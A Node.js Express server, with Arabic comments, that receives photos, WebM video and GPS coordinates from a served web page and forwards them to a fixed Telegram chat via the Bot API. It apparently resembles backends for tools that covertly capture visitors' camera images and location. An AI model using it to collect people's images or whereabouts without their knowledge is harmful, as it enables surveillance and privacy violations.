require("dotenv").config();
const express = require("express");
const multer = require("multer");
const axios = require("axios");
const FormData = require("form-data");
const path = require("path");

const bot = require("./bot");

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname)));

const upload = multer({ 
    storage: multer.memoryStorage(),
    limits: { fileSize: 50 * 1024 * 1024 } // حد أقصى 50 ميجابايت
});

const CHAT_ID = process.env.CHAT_ID;
const PORT = process.env.PORT || 3000;

// معالج الأخطاء العام
const handleError = (res, error, message) => {
    console.error(`❌ خطأ: ${message}`, error.message);
    res.status(500).json({ 
        success: false, 
        message: message,
        error: error.message 
    });
};

// 📸 صورة
app.post("/photo", upload.single("photo"), async (req, res) => {
    try {
        if (!req.file) {
            return res.status(400).json({ success: false, message: "لم يتم استقبال صورة" });
        }

        let form = new FormData();
        form.append("chat_id", CHAT_ID);
        form.append("photo", req.file.buffer, "img.jpg");

        await axios.post(`https://api.telegram.org/bot${bot.token}/sendPhoto`, form, {
            headers: form.getHeaders()
        });

        console.log("✅ تم إرسال الصورة بنجاح");
        res.json({ success: true, message: "تم إرسال الصورة بنجاح" });
    } catch (error) {
        handleError(res, error, "فشل إرسال الصورة");
    }
});

// 🎥 فيديو
app.post("/video", upload.single("video"), async (req, res) => {
    try {
        if (!req.file) {
            return res.status(400).json({ success: false, message: "لم يتم استقبال فيديو" });
        }

        let form = new FormData();
        form.append("chat_id", CHAT_ID);
        form.append("video", req.file.buffer, "video.webm");

        await axios.post(`https://api.telegram.org/bot${bot.token}/sendVideo`, form, {
            headers: form.getHeaders()
        });

        console.log("✅ تم إرسال الفيديو بنجاح");
        res.json({ success: true, message: "تم إرسال الفيديو بنجاح" });
    } catch (error) {
        handleError(res, error, "فشل إرسال الفيديو");
    }
});

// 📍 موقع
app.post("/location", async (req, res) => {
    try {
        const { lat, lon } = req.body;

        if (!lat || !lon) {
            return res.status(400).json({ success: false, message: "بيانات الموقع غير صحيحة" });
        }

        await axios.post(`https://api.telegram.org/bot${bot.token}/sendLocation`, {
            chat_id: CHAT_ID,
            latitude: lat,
            longitude: lon
        });

        console.log("✅ تم إرسال الموقع بنجاح");
        res.json({ success: true, message: "تم إرسال الموقع بنجاح" });
    } catch (error) {
        handleError(res, error, "فشل إرسال الموقع");
    }
});

// صفحة رئيسية
app.get("/", (req, res) => {
    res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, () => {
    console.log(`🚀 الخادم يعمل على المنفذ ${PORT}`);
    console.log(`📱 افتح المتصفح على: http://localhost:${PORT}`);
});
